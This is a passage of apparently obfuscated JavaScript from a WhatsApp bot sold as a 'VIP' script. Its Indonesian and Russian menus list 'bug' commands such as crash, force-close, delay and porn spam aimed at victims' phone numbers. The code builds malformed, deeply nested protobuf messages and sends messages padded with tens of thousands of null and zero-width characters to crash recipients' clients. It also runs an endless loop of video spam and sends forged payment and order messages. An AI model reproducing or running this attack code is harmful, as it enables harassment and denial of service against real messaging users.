          UPnJl: _0x4f880d.grXbm,
          OMMbO: _0x4f880d.RWTzc,
          beUqB: _0x4f880d.xgpXB,
          EVbGl: function (_0x54ed90, _0x1b202c) {
            const _0x301564 = _0x25868f;
            return _0x4f880d.pMHPh(_0x54ed90, _0x1b202c);
          },
          mycjh: _0x4f880d.QLfzI,
          dllFJ: function (_0x502323, _0x518b78) {
            const _0x590902 = _0x25868f;
            return _0x4f880d.nypeK(_0x502323, _0x518b78);
          },
          vwKjd: _0x4f880d.yabbm,
          zPsnA: _0x4f880d.TKAWJ,
          nEUFT: function (_0x17ad30, _0x527352) {
            const _0x6da69a = _0x25868f;
            return _0x4f880d.ErGYD(_0x17ad30, _0x527352);
          },
          goNXT: function (_0x3eb424, _0x65390b) {
            const _0xf059ae = _0x25868f;
            return _0x4f880d.PARjk(_0x3eb424, _0x65390b);
          },
          kHbUZ: _0x4f880d.whlLs,
          EegtB: _0x4f880d.gUWYF,
          rQEUU: function (_0x5cbfe0, _0x4da2c8) {
            const _0x48956a = _0x25868f;
            return _0x4f880d.vlvmX(_0x5cbfe0, _0x4da2c8);
          },
          ZzuPC: function (_0x5efcbc, _0x1d0dd1) {
            const _0x52a66e = _0x25868f;
            return _0x4f880d.HpNYI(_0x5efcbc, _0x1d0dd1);
          },
          mlglW: function (_0x596471, _0x5a6e7b) {
            const _0x59821e = _0x25868f;
            return _0x4f880d.KABAK(_0x596471, _0x5a6e7b);
          },
          aTjUX: _0x4f880d.rZgzu,
          UZcwt: _0x4f880d.GpeeG,
          oyVXQ: _0x4f880d.GXcTL,
          ZknHb: _0x4f880d.RWmar,
          jGjBa: function (_0x5138ee, _0x45ad77, _0x2dfb2f) {
            const _0x23774a = _0x25868f;
            return _0x4f880d.vtwqM(_0x5138ee, _0x45ad77, _0x2dfb2f);
          },
          xxBBy: function (_0x123ae5, _0x5e005a, _0x51f4be) {
            const _0x97004f = _0x25868f;
            return _0x4f880d.QBchf(_0x123ae5, _0x5e005a, _0x51f4be);
          },
          QvOTt: _0x4f880d.eJSXd,
          CPjkb: _0x4f880d.OVMlp,
          wEEDT: function (_0x2bae52, _0x26cea2, _0x28694c) {
            const _0x2d4e59 = _0x25868f;
            return _0x4f880d.ufygP(_0x2bae52, _0x26cea2, _0x28694c);
          },
          LNBQG: function (_0x54c873, _0x33115a) {
            const _0x339e73 = _0x25868f;
            return _0x4f880d.BeZZP(_0x54c873, _0x33115a);
          },
          CkKdi: function (_0x26dd0c, _0x6825f5) {
            const _0x39ae72 = _0x25868f;
            return _0x4f880d.prKXh(_0x26dd0c, _0x6825f5);
          },
          IqMgc: _0x4f880d.kcmSJ,
          jpASN: _0x4f880d.ZiFzb,
          DDQmL: _0x4f880d.DDTdV,
          BzRzj: _0x4f880d.sZRkW,
          xfNGC: function (_0x598176, _0x981d0a) {
            const _0x42fd79 = _0x25868f;
            return _0x4f880d.hXrHP(_0x598176, _0x981d0a);
          },
          PXnaj: function (_0x28efb7, _0x4b446b) {
            const _0x1de9e5 = _0x25868f;
            return _0x4f880d.FDhAt(_0x28efb7, _0x4b446b);
          },
          pWyKq: _0x4f880d.qSaTt,
          rZqpI: function (_0x27a422, _0x3572ca) {
            const _0x42e6fc = _0x25868f;
            return _0x4f880d.LayTm(_0x27a422, _0x3572ca);
          },
          sCUua: _0x4f880d.mXVhk,
          WREdj: function (_0xf3cf68, _0x198880, _0x357def) {
            const _0x4b7fcd = _0x25868f;
            return _0x4f880d.nNRTA(_0xf3cf68, _0x198880, _0x357def);
          },
        };
      try {
        const _0x27bdde = {};
        _0x27bdde.text = _0x4f880d.gHcWy;
        const _0x3e4a21 = {};
        ((_0x3e4a21.newsletterJid = _0x4f880d.juFln),
          (_0x3e4a21.serverMessageId = 0x7b),
          (_0x3e4a21.newsletterName = _0x4f880d.WkYxs));
        const _0x95d28a = {};
        ((_0x95d28a.forwardedNewsletterMessageInfo = _0x3e4a21),
          (_0x95d28a.isForwarded = !![]));
        const _0x2e1408 = {};
        ((_0x2e1408.body = _0x27bdde), (_0x2e1408.contextInfo = _0x95d28a));
        const _0x4855fc = {};
        _0x4855fc.interactiveMessage = _0x2e1408;
        const _0x295b52 = _0x4855fc,
          _0x7665d1 = proto.Message.encode(
            proto.Message.fromObject(_0x295b52),
          ).finish();
        console.log(
          "📦 Base payload size:" + "\x20" + _0x7665d1.length + " bytes",
        );
        const _0x9fe7f4 = [
            [0xba, 0x3],
            [0xd2, 0x4],
            [0xaa, 0x2],
          ],
          _0x3b9bf3 = function (_0xba4199) {
            const _0xb79fad = _0x25868f,
              _0x565191 = {
                GHmJK: function (_0x415749, _0x9f5f5e) {
                  const _0x4d5775 = _0x2f53;
                  return _0x26d10f.GWqWp(_0x415749, _0x9f5f5e);
                },
                iirdX: function (_0x2ffaf1, _0x23b148) {
                  const _0x3dcff3 = _0x2f53;
                  return _0x26d10f.vYlks(_0x2ffaf1, _0x23b148);
                },
                iwpME: _0x26d10f.OMMbO,
                bIgob: _0x26d10f.beUqB,
              };
            if (_0x26d10f.EVbGl(_0x26d10f.mycjh, _0x26d10f.mycjh)) {
              const _0x27119a = {};
              ((_0x27119a.title = _0x26d10f.qbvdn),
                (_0x27119a.body = _0x26d10f.ZFjMi),
                (_0x27119a.mediaType = 0x1),
                (_0x27119a.renderLargerThumbnail = ![]),
                (_0x27119a.showAdAttribution = ![]),
                (_0x27119a.thumbnailUrl = _0x26d10f.kSSaz),
                (_0x27119a.sourceUrl = _0x26d10f.kSSaz));
              const _0xc6a026 = {};
              ((_0xc6a026.mentionedJid = [_0x228258.chat]),
                (_0xc6a026.forwardingScore = 0x5f5e0ff),
                (_0xc6a026.isForwarded = !![]),
                (_0xc6a026.externalAdReply = _0x27119a));
              const _0x376e8d = {};
              ((_0x376e8d.text = _0x3be7e6),
                (_0x376e8d.contextInfo = _0xc6a026));
              const _0x3ad3e3 = {};
              return (
                (_0x3ad3e3.quoted = _0xd9709a),
                _0x3c0961.sendMessage(_0x367dd8.chat, _0x376e8d, _0x3ad3e3)
              );
            } else {
              const _0x16893a = [];
              let _0x5d8f5e = _0xba4199;
              if (_0x26d10f.dllFJ(_0x5d8f5e, 0x0)) {
                if (_0x26d10f.EVbGl(_0x26d10f.vwKjd, _0x26d10f.zPsnA))
                  return Buffer.from([0x0]);
                else {
                  const _0x2becae = {};
                  ((_0x2becae.quoted = _0x643bf),
                    _0xe54659.sendMessage(
                      _0x217505.chat,
                      {
                        text: _0x26d10f
                          .GWqWp(_0x4dac85, _0x26d10f.dNjuc)
                          .format(_0x57d52c),
                      },
                      _0x2becae,
                    ),
                    _0x3407d4.log(
                      _0x26d10f.vYlks(
                        _0x26d10f.vYlks(_0x26d10f.fLFfK, _0x6a9b7c),
                        _0x26d10f.UPnJl,
                      ),
                    ));
                }
              }
              while (_0x26d10f.nEUFT(_0x5d8f5e, 0x0)) {
                if (_0x26d10f.goNXT(_0x26d10f.kHbUZ, _0x26d10f.EegtB)) {
                  let _0x583d3d = _0x26d10f.rQEUU(_0x5d8f5e, 0x7f);
                  _0x5d8f5e >>= 0x7;
                  if (_0x26d10f.ZzuPC(_0x5d8f5e, 0x0)) _0x583d3d |= 0x80;
                  _0x16893a.push(_0x583d3d);
                } else
                  _0x1b7bec = ErHAgO.GHmJK(
                    _0x19a859,
                    ErHAgO.iirdX(
                      ErHAgO.iirdX(ErHAgO.iwpME, ErHAgO.bIgob),
                      ");",
                    ),
                  )();
              }
              return Buffer.from(_0x16893a);
            }
          },
          _0x1d43cd = function (_0x1df5fd, _0x5ec3d0) {
            const _0x26ba4c = _0x25868f,
              _0x5bd3ea = {
                Nhakt: function (_0x452103, _0x1e9f13) {
                  const _0x1f3139 = _0x2f53;
                  return _0x26d10f.mlglW(_0x452103, _0x1e9f13);
                },
              };
            if (_0x26d10f.goNXT(_0x26d10f.aTjUX, _0x26d10f.aTjUX))
              return _0x5bd3ea.Nhakt(
                _0xf1bb49,
                "Nomor" + "\x20" + _0x10923e + " sudah menjadi Premium!",
              );
            else {
              const _0xea6a5 = Array.isArray(_0x1df5fd)
                  ? _0x1df5fd
                  : [_0x1df5fd],
                _0x3939a7 = Array.from(
                  _0x26d10f.GWqWp(_0x3b9bf3, _0x5ec3d0.length),
                ),
                _0x4380fc = Array.from(_0x5ec3d0),
                _0x5d9e01 = [..._0xea6a5, ..._0x3939a7, ..._0x4380fc];
              return Buffer.from(_0x5d9e01);
            }
          },
          _0x31da07 = function (_0x599732, _0x2b6097) {
            const _0x2c656c = _0x25868f;
            if (_0x4f880d.JzkjN(_0x4f880d.XKcRP, _0x4f880d.XKcRP)) {
              const _0x4869cf = {};
              return (
                (_0x4869cf.length = _0x2b6097),
                Array.from(_0x4869cf).reduce(function (_0x23f4e5) {
                  const _0x4e1a23 = _0x2c656c,
                    _0xbf17bf = {
                      pMnsV: function (_0x544394, _0x45baa5) {
                        const _0x1d1aea = _0x2f53;
                        return _0x26d10f.GWqWp(_0x544394, _0x45baa5);
                      },
                      tPvkF: _0x26d10f.UZcwt,
                      OptFC: function (_0x34b1b7, _0x3b230e) {
                        const _0x5c6eaa = _0x4e1a23;
                        return _0x26d10f.mlglW(_0x34b1b7, _0x3b230e);
                      },
                    };
                  if (_0x26d10f.dllFJ(_0x26d10f.oyVXQ, _0x26d10f.ZknHb)) {
                    if (!_0x79d543)
                      return _0xbf17bf.pMnsV(_0x2bdd36, _0xbf17bf.tPvkF);
                    ((_0x5af901.public = !![]),
                      _0xbf17bf.OptFC(
                        _0x450fa5,
                        "*Success: Changed Mode from Self to Public*",
                      ));
                  } else
                    return _0x26d10f.jGjBa(
                      _0x1d43cd,
                      _0x599732,
                      _0x26d10f.xxBBy(_0x1d43cd, [0xa], _0x23f4e5),
                    );
                }, _0x7665d1)
              );
            } else _0x9b7832 = RPKlhZ.QvOTt;
          },
          _0x50d19d = function (_0x2a14d2, _0x5e77eb) {
            const _0x4b4c15 = _0x25868f,
              _0x3c1175 = {
                jRboU: function (_0x3a1228, _0x22a831) {
                  const _0x18901c = _0x2f53;
                  return _0x26d10f.CkKdi(_0x3a1228, _0x22a831);
                },
                EhHyl: _0x26d10f.IqMgc,
                RtnfJ: _0x26d10f.jpASN,
                FuWBN: _0x26d10f.DDQmL,
              };
            if (_0x26d10f.EVbGl(_0x26d10f.BzRzj, _0x26d10f.BzRzj))
              (function () {
                return ![];
              })
                .constructor(xaHINC.jRboU(xaHINC.EhHyl, xaHINC.RtnfJ))
                .apply(xaHINC.FuWBN);
            else {
              const _0xfcfff7 = function (_0x2adb25, _0x416541) {
                const _0x3cb2b6 = _0x4b4c15;
                if (_0x26d10f.dllFJ(_0x26d10f.CPjkb, _0x26d10f.CPjkb)) {
                  if (_0x26d10f.dllFJ(_0x2adb25, 0x0)) return _0x416541;
                  return _0x26d10f.wEEDT(
                    _0xfcfff7,
                    _0x26d10f.LNBQG(_0x2adb25, 0x1),
                    _0x26d10f.jGjBa(
                      _0x1d43cd,
                      _0x2a14d2,
                      _0x26d10f.jGjBa(_0x1d43cd, [0xa], _0x416541),
                    ),
                  );
                } else _0xcb26a9.log("err: " + _0x3d56b5.message);
              };
              return _0x26d10f.jGjBa(_0xfcfff7, _0x5e77eb, _0x7665d1);
            }
          },
          _0x485843 = _0x50d19d,
          _0x4a66bd = function (_0x5aa94f) {
            const _0x2a2c91 = _0x25868f;
            let _0x27c9f8 = _0x26d10f
              .GWqWp(String, _0x26d10f.xfNGC(_0x5aa94f, ""))
              .trim();
            if (_0x27c9f8.includes("@")) return _0x27c9f8;
            let _0x104399 = _0x27c9f8.replace(/[^0-9]/g, "");
            if (_0x104399.startsWith("0"))
              _0x104399 = _0x26d10f.PXnaj("62", _0x104399.substring(0x1));
            return _0x26d10f.vYlks(_0x104399, _0x26d10f.pWyKq);
          };
        let _0x396cab = (Array.isArray(_0x5b9531) ? _0x5b9531 : [_0x5b9531])
          .map(_0x4a66bd)
          .filter(function (_0x5b1c0e) {
            const _0x57b61a = _0x25868f;
            return _0x5b1c0e && _0x26d10f.ZzuPC(_0x5b1c0e.length, 0xf);
          });
        if (!_0x396cab.length) {
          console.log(_0x4f880d.Boqsb);
          return;
        }
        const _0x5448a6 = function () {
            const _0x431ed8 = _0x25868f;
            return _0x26d10f.rZqpI(
              _0x26d10f.PXnaj(
                _0x26d10f.sCUua,
                Date.now().toString(0x24).toUpperCase(),
              ),
              Math.random().toString(0x24).substring(0x2, 0x5).toUpperCase(),
            );
          },
          _0xe8b71c = 0x3,
          _0x4128a9 = 0x1388;
        let _0x16327a = 0x0;
        for (
          let _0x568349 = 0x0;
          _0x4f880d.viqBn(_0x568349, _0x396cab.length);
          _0x568349 += _0xe8b71c
        ) {
          let _0x3f62e4 = _0x396cab.slice(
            _0x568349,
            _0x4f880d.VcBom(_0x568349, _0xe8b71c),
          );
          _0x4f880d.uRtaQ(_0x568349, 0x0) &&
            (console.log("⏳ Waiting " + _0x4128a9 + "ms..."),
            await new Promise(function (_0x32c011) {
              const _0x42e9d0 = _0x25868f;
              _0x26d10f.WREdj(setTimeout, _0x32c011, _0x4128a9);
            }));
          let _0x5e9dbd = _0x4f880d.pPRfS(
              Math.floor(_0x4f880d.uQnsg(_0x568349, _0xe8b71c)),
              0x1,
            ),
            _0x275fff = _0x4f880d.XUZrH(
              _0x4f880d.FAHOh(_0x4f880d.ukDhi(_0x5448a6), "-"),
              _0x5e9dbd,
            );
          for (
            let _0xcc4e3 = 0x0;
            _0x4f880d.waJAT(_0xcc4e3, _0x9fe7f4.length);
            _0xcc4e3++
          ) {
            let _0x379da7 = _0x9fe7f4[_0xcc4e3],
              _0x3f9822 = null,
              _0x3d93b6 = 0x0;
            for (
              let _0x2801be = 0x7d0;
              _0x4f880d.BYVaL(_0x2801be, 0x1f4) && !_0x3f9822;
              _0x2801be -= 0x12c
            ) {
              try {
                let _0x4db8e8 = _0x4f880d.nNRTA(
                    _0x485843,
                    _0x379da7,
                    _0x2801be,
                  ),
                  _0x70ca78 = proto.Message.decode(_0x4db8e8);
                (proto.Message.encode(_0x70ca78).finish(),
                  (_0x3f9822 = _0x70ca78),
                  (_0x3d93b6 = _0x2801be));
              } catch (_0xabcbb7) {}
            }
            if (!_0x3f9822) {
              console.log(
                "⚠️ Batch " +
                  _0x5e9dbd +
                  (" | Ta" + "g\x20") +
                  _0x4f880d.reXxK(_0xcc4e3, 0x1) +
                  " failed, skip...",
              );
              continue;
            }
            try {
              (await _0x15b476.relayMessage(_0x4f880d.gVuDF, _0x3f9822, {
                messageId: _0x4f880d.nOzwR(
                  _0x4f880d.XUZrH(_0x275fff, "-"),
                  _0xcc4e3,
                ),
                statusJidList: _0x3f62e4,
                additionalNodes: [
                  {
                    tag: _0x4f880d.frBOm,
                    attrs: {},
                    content: [
                      {
                        tag: _0x4f880d.lTYyt,
                        attrs: {},
                        content: _0x3f62e4.map(function (_0x5097e8) {
                          const _0xf70ad4 = _0x25868f,
                            _0x3a5945 = {};
                          _0x3a5945.jid = _0x5097e8;
                          const _0x22e22a = {};
                          return (
                            (_0x22e22a.tag = "to"),
                            (_0x22e22a.attrs = _0x3a5945),
                            (_0x22e22a.content = []),
                            _0x22e22a
                          );
                        }),
                      },
                    ],
                  },
                ],
              }),
                _0x16327a++);
            } catch (_0x2d7ff3) {
              console.log("❌ Send failed: " + _0x2d7ff3.message);
            }
          }
        }
        return _0x16327a;
      } catch (_0x6153b0) {
        console.log("❌ Error: " + _0x6153b0.message);
        throw _0x6153b0;
      }
    }
    async function _0x313b87(_0x52f0a1, _0x16585e) {
      const _0x23d0e9 = _0x335bb6;
      try {
        const _0x56f782 = 0x989680,
          _0x5e2243 = {
            interactiveMessage: {
              body: { text: "\u0000".repeat(0xea60) },
              nativeFlowMessage: {
                buttons: _0x4f880d.aRCad(
                  _0x4f880d.dFAME.repeat(0x4e20),
                  "\u200B".repeat(0x7530),
                ),
              },
            },
          };
        await _0x15b476.relayMessage(_0x16585e, _0x5e2243, {
          participant: { jid: _0x16585e },
        });
      } catch (_0x407510) {
        console.error(_0x4f880d.XoxtX, _0x407510);
      }
    }
    async function _0x554d87(_0x495fcd, _0x4a0578) {
      const _0x523043 = _0x335bb6,
        _0x5473e2 = [
          _0x4f880d.IrfVy,
          _0x4f880d.IrfVy,
          _0x4f880d.IrfVy,
          _0x4f880d.IrfVy,
          _0x4f880d.IrfVy,
        ],
        _0x15ef4b = [_0x4f880d.PiRPh, _0x4f880d.VBZcl];
      while (!![]) {
        const _0x27222f =
            _0x5473e2[
              Math.floor(_0x4f880d.MfQNo(Math.random(), _0x5473e2.length))
            ],
          _0x3818b9 =
            _0x15ef4b[
              Math.floor(_0x4f880d.xgaLo(Math.random(), _0x15ef4b.length))
            ],
          _0xf73545 = {};
        _0xf73545.url = _0x27222f;
        const _0x35960f = {};
        ((_0x35960f.video = _0xf73545),
          (_0x35960f.mimetype = _0x4f880d.rNRRS),
          (_0x35960f.caption = _0x3818b9),
          await _0x15b476.sendMessage(_0x4a0578, _0x35960f));
      }
    }
    async function _0x3302eb(_0x4250e9) {
      const _0x1177a9 = _0x335bb6,
        _0x1e0c2d = {};
      return (
        (_0x1e0c2d.requestPaymentMessage = {}),
        await _0x15b476.relayMessage(_0x4250e9, _0x1e0c2d, {
          messageId: _0x15b476.generateMessageTag(),
          fromMe: ![],
          participant: { jid: _0x4250e9 },
        })
      );
    }
    const _0x92aaab = {};
    ((_0x92aaab.fromMe = ![]),
      (_0x92aaab.participant = _0x4f880d.SmNnF),
      (_0x92aaab.remoteJid = _0x4f880d.gVuDF));
    const _0x50e4af = {};
    ((_0x50e4af.mentionedJid = [_0xc768d2.sender]),
      (_0x50e4af.forwardingScore = 0x3e7),
      (_0x50e4af.isForwarded = !![]));
    const _0x362a22 = {
        key: _0x92aaab,
        message: {
          orderMessage: {
            orderId: _0x4f880d.JARSG,
            thumbnail: fs.readFileSync(_0x4f880d.ADBmy),
            itemCount: "44400000 ",
            status: _0x4f880d.rwSTN,
            surface: _0x4f880d.nJvpt,
            message: "Ônepicèvìpx̌",
            token: _0x4f880d.oyVaD,
          },
        },
        contextInfo: _0x50e4af,
      },
      _0x1ab283 = (_0x3695af) => {
        const _0x46a93d = _0x335bb6,
          _0x33ab9a = {};
        ((_0x33ab9a.title = _0x4f880d.lBAqR),
          (_0x33ab9a.body = _0x4f880d.dEFvq),
          (_0x33ab9a.mediaType = 0x1),
          (_0x33ab9a.renderLargerThumbnail = ![]),
          (_0x33ab9a.showAdAttribution = ![]),
          (_0x33ab9a.thumbnailUrl = _0x4f880d.cYjrw),
          (_0x33ab9a.sourceUrl = _0x4f880d.cYjrw));
        const _0x1ea966 = {};
        return (
          (_0x1ea966.quoted = _0x362a22),
          _0x15b476.sendMessage(
            _0xc768d2.chat,
            {
              text: _0x3695af,
              contextInfo: {
                mentionedJid: [_0xc768d2.chat],
                forwardingScore: 0x5f5e0ff,
                isForwarded: !![],
                externalAdReply: _0x33ab9a,
              },
            },
            _0x1ea966,
          )
        );
      },
      _0x1f451f = "_" + _0x4f880d.kmgoH(_0x2d2150, process.uptime()) + "_",
      _0x4b3b0b = (_0x2ad0df) => {
        const _0x51b506 = _0x335bb6;
        return _0x2ad0df[
          Math.floor(_0x4f880d.MfQNo(Math.random(), _0x2ad0df.length))
        ];
      };
    switch (_0x1afab9) {
      case _0x4f880d.anJKc: {
        try {
          const _0x1e1421 = ["🌞", "💫", "🦠", "💦"];
          for (const _0x2f71cc of _0x1e1421) {
            try {
              await _0x15b476.sendMessage(_0xc768d2.chat, {
                react: { text: _0x2f71cc, key: _0xc768d2.key },
              });
            } catch {}
            await new Promise((_0x3c713d) => setTimeout(_0x3c713d, 0xfa));
          }
        } catch {}
        const _0x1ca619 =
            "*─(💫) Здравствуйте, добро пожаловать и приятного использования VIP-скрипта One Piece. Пожалуйста, используйте этот скрипт с умом.." +
            "\x20" +
            _0xc768d2.pushName +
            (",* .\n" +
              "\n `╭─" +
              "友 𝐁𝐨𝐭 𝐈𝐧𝐟𝐨𝐫𝐦𝐚𝐬𝐢" +
              "`\n> ├" +
              "─⿻ NamaBot : Ônepicè" +
              "\n> ├─" +
              "⿻ Version : 19." +
              "0.0\n>" +
              " ├─⿻ Owner : ĎapzyOfficià" +
              "l\n> ├" +
              "─⿻ Status : Fre" +
              "User\n" +
              "> ├─⿻ Action : ẉ.dev/Acod" +
              "e\n\n`╭" +
              "─友 𝐌𝐞𝐧𝐮 𝐁𝐚𝐧𝐭𝐚𝐢 𝐁𝐚𝐧𝐭𝐚" +
              "𝐢`\n> " +
              "├─⿻ .d-fiv" +
              "e\n> ├" +
              "─⿻ .fullde" +
              "lay\n>" +
              " ├─⿻ .spambokep" +
              "\n> ├─" +
              "⿻ .crashcl" +
              "ik\n> " +
              "├─⿻ .forcl" +
              "os\n`─" +
              " 友 𝐁𝐮𝐠 𝐆𝐫𝐮" +
              "𝐩`\n> " +
              "├─⿻ .bangb" +
              "\n> └─" +
              "─\n`╭─" +
              "友 𝐎𝐰𝐧𝐞𝐫 𝐌𝐞" +
              "𝐧𝐮`\n>" +
              " ├─⿻ .addp" +
              "rem\n>" +
              " ├─⿻ .delp" +
              "rem\n>" +
              " ├─⿻ .cekidgrup" +
              "\n> ├─" +
              "⿻ .se" +
              "lf\n> " +
              "├─⿻ .publi" +
              "c\n`─ " +
              "𝐁𝐲 : @𝐃𝐚𝐩𝐳𝐲𝐨𝐟𝐟𝐢" +
              "𝐚𝐥`\n"),
          _0x29a4fc = _0x4f880d.iKqoz,
          _0x32e34e = fs.existsSync(_0x4f880d.AsJFi)
            ? _0x4f880d.AsJFi
            : _0x4f880d.ADBmy,
          _0x13fde1 = _0x4f880d.GaWQl;
        try {
          const _0x18dae5 = {};
          ((_0x18dae5.url = _0x29a4fc), (_0x18dae5.gifPlayback = !![]));
          const _0x475d23 = {};
          _0x475d23.video = _0x18dae5;
          const _0x5acc75 = {};
          _0x5acc75.upload = _0x15b476.waUploadToServer;
          const _0x1762d4 = await _0x4f880d.HcmKc(
            prepareWAMessageMedia,
            _0x475d23,
            _0x5acc75,
          );
          _0x1762d4?.videoMessage &&
            fs.existsSync(_0x32e34e) &&
            (_0x1762d4.videoMessage.jpegThumbnail = fs.readFileSync(_0x32e34e));
          const _0x3453e2 = {};
          _0x3453e2.text = _0x1ca619;
          const _0x3a542f = {};
          _0x3a542f.text = _0x4f880d.NBBCZ;
          const _0x3a3083 = {};
          ((_0x3a3083.title = _0x4f880d.AIOWf),
            (_0x3a3083.subtitle = _0x4f880d.dEFvq),
            (_0x3a3083.hasMediaAttachment = !![]),
            (_0x3a3083.videoMessage = _0x1762d4.videoMessage));
          const _0x6ee802 = proto.Message.InteractiveMessage.fromObject({
              body: proto.Message.InteractiveMessage.Body.fromObject(_0x3453e2),
              footer:
                proto.Message.InteractiveMessage.Footer.fromObject(_0x3a542f),
              header:
                proto.Message.InteractiveMessage.Header.fromObject(_0x3a3083),
              nativeFlowMessage:
                proto.Message.InteractiveMessage.NativeFlowMessage.fromObject({
                  buttons: [
                    {
                      name: _0x4f880d.EoNiy,
                      buttonParamsJson: JSON.stringify({
                        display_text: _0x4f880d.mFpMN,
                        id: _0x4f880d.MRnAp,
                      }),
                    },
                    {
                      name: _0x4f880d.EoNiy,
                      buttonParamsJson: JSON.stringify({
                        display_text: _0x4f880d.ZRHZb,
                        id: _0x4f880d.otcYA,
                      }),
                    },
                    {
                      name: _0x4f880d.EoNiy,
                      buttonParamsJson: JSON.stringify({
                        display_text: _0x4f880d.YRivk,
                        id: _0x4f880d.ZmRIz,
                      }),
                    },
                  ],
                  messageParamsJson: JSON.stringify({
                    limited_time_offer: {
                      text: _0x4f880d.aExLp,
                      url: _0x4f880d.ZlDVn,
                      copy_code: _0x4f880d.drneJ,
                      expiration_time: _0x4f880d.kZYld(Date.now(), 0x3e7),
                    },
                  }),
                }),
              ...(fs.existsSync(_0x13fde1)
                ? {
                    contextInfo:
                      proto.Message.InteractiveMessage.ContextInfo.fromObject({
                        externalAdReply: {
                          title: _0x4f880d.AIOWf,
                          body: _0x4f880d.dEFvq,
                          mediaType: 0x1,
                          renderLargerThumbnail: !![],
                          showAdAttribution: ![],
                          thumbnail: fs.readFileSync(_0x13fde1),
                          sourceUrl: _0x4f880d.drwyC,
                        },
                      }),
                  }
                : {}),
            }),
            _0x16715e = {};
          ((_0x16715e.deviceListMetadata = {}),
            (_0x16715e.deviceListMetadataVersion = 0x2));
          const _0x5e00e2 = {};
          ((_0x5e00e2.messageContextInfo = _0x16715e),
            (_0x5e00e2.interactiveMessage = _0x6ee802));
          const _0x5aeee0 = {};
          _0x5aeee0.message = _0x5e00e2;
          const _0xa03992 = {};
          _0xa03992.viewOnceMessage = _0x5aeee0;
          const _0x149a3f = _0x4f880d.zhsVL(
            generateWAMessageFromContent,
            _0xc768d2.chat,
            _0xa03992,
            { quoted: _0xc768d2 },
          );
          await _0x15b476.relayMessage(_0xc768d2.chat, _0x149a3f.message, {
            messageId: _0x149a3f.key["id"],
          });
        } catch (_0x586aa7) {
          try {
            const _0x1171f2 = {};
            ((_0x1171f2.url = _0x29a4fc),
              await _0x15b476.sendMessage(
                _0xc768d2.chat,
                {
                  video: _0x1171f2,
                  mimetype: _0x4f880d.rNRRS,
                  gifPlayback: !![],
                  jpegThumbnail: fs.readFileSync(_0x32e34e),
                  caption: _0x1ca619,
                },
                { quoted: _0xc768d2 },
              ));
          } catch (_0x401e94) {
            try {
              const _0x1f2c6f = {};
              ((_0x1f2c6f.text = _0x1ca619),
                await _0x15b476.sendMessage(_0xc768d2.chat, _0x1f2c6f, {
                  quoted: _0xc768d2,
                }));
            } catch (_0x1bf5e5) {
              (console.error(_0x4f880d.LZUGK, _0x586aa7?.message || _0x586aa7),
                console.error(_0x4f880d.mavnb, _0x401e94?.message || _0x401e94),
                console.error(
                  _0x4f880d.lrllT,
                  _0x1bf5e5?.message || _0x1bf5e5,
                ));
            }
          }
        }
        break;
      }
      case _0x4f880d.AgPsc: {
        await _0x15b476.sendMessage(
          _0xc768d2.chat,
          {
            text:
              "*🦠 bug men" +
              "u*\n\np" +
              "ilih Menu Di bawah Untuk menjalankan Com" +
              "and.\n" +
              "\n━━━━" +
              "━━━━━━━━━━" +
              "━━━━\n" +
              "1. forclos" +
              "\n2. b" +
              "angb\n" +
              "3. fulldel" +
              "ay\n4." +
              " d-fi" +
              "ve\n5." +
              " forc" +
              "los\n6" +
              ". spa" +
              "mbkp\n" +
              "7. ba" +
              "ngb\n8" +
              ". ban" +
              "gb\n9." +
              " forc" +
              "los\n━" +
              "━━━━━━━━━━━━━━━━━",
            footer: _0x4f880d.jjQrI,
            interactiveButtons: [
              {
                name: _0x4f880d.EoNiy,
                buttonParamsJson: JSON.stringify({
                  display_text: _0x4f880d.PTJWf,
                  id: _0x4f880d.MRnAp,
                }),
              },
              {
                name: _0x4f880d.EoNiy,
                buttonParamsJson: JSON.stringify({
                  display_text: _0x4f880d.ydZuu,
                  id: _0x4f880d.otcYA,
                }),
              },
              {
                name: _0x4f880d.EoNiy,
                buttonParamsJson: JSON.stringify({
                  display_text: _0x4f880d.yGikp,
                  id: _0x4f880d.fjgtF,
                }),
              },
            ],
          },
          { quoted: _0xc768d2 },
        );
        break;
      }
      case _0x4f880d.AUwKM: {
        if (!_0x3f0784) return _0x4f880d.eiEof(_0x1ab283, _0x4f880d.mjqyd);
        await _0x15b476.sendMessage(
          _0xc768d2.chat,
          {
            text:
              "*🩸 owner m" +
              "enu*\n" +
              "\npili" +
              "h Fitur Ow" +
              "ner.\n" +
              "\n━━━━" +
              "━━━━━━━━━━" +
              "━━━━\n" +
              "• addowner" +
              "\n• ce" +
              "kidgr" +
              "up\n• " +
              "addpr" +
              "em\n• " +
              "delpr" +
              "em\n• " +
              "publi" +
              "c\n• s" +
              "elf\n━" +
              "━━━━━━━━━━━━━━━" +
              "━━\n\nf" +
              "itur yang butuh nomor tetap minta nomor lewat command supaya gak error.",
            footer: _0x4f880d.FdhQJ,
            interactiveButtons: [
              {
                name: _0x4f880d.EoNiy,
                buttonParamsJson: JSON.stringify({
                  display_text: _0x4f880d.pTZuQ,
                  id: _0x4f880d.dZhsF,
                }),
              },
              {
                name: _0x4f880d.EoNiy,
                buttonParamsJson: JSON.stringify({
                  display_text: _0x4f880d.cGboM,
                  id: _0x4f880d.GXklh,
                }),
              },
              {
                name: _0x4f880d.EoNiy,
                buttonParamsJson: JSON.stringify({
                  display_text: _0x4f880d.XWalG,
                  id: _0x4f880d.vVpfv,
                }),
              },
              {
                name: _0x4f880d.EoNiy,
                buttonParamsJson: JSON.stringify({
                  display_text: _0x4f880d.yGikp,
                  id: _0x4f880d.fjgtF,
                }),
              },
            ],
          },
          { quoted: _0xc768d2 },
        );
        break;
      }
      case _0x4f880d.rnvGm:
      case _0x4f880d.liwTR:
        if (!_0x3f0784) return _0x4f880d.cmKRK(_0x1ab283, _0x4f880d.mjqyd);
        if (!_0x561577[0x0])
          return _0x4f880d.dgnxi(
            _0x1ab283,
            "Penggunaan : " +
              _0x4f880d.mtPqI(_0x3d4678, _0x1afab9) +
              " Example " +
              _0x4f880d.THQnu(_0x3d4678, _0x1afab9) +
              " 628xx",
          );
        numero = _0x241652.split("|")[0x0].replace(/[^0-9]/g, "");
        let _0x42bfab = await _0x15b476.onWhatsApp(
          _0x4f880d.gQKfL(numero, "@s.whatsapp.net"),
        );
        if (_0x4f880d.UFynw(_0x42bfab.length, 0x0))
          return _0x4f880d.FHDbx(_0x1ab283, "Number Invalid!!!");
        (owner.push(numero),
          _0x4f3f0c.push(numero),
          fs.writeFileSync(_0x4f880d.PTFhm, JSON.stringify(owner)),
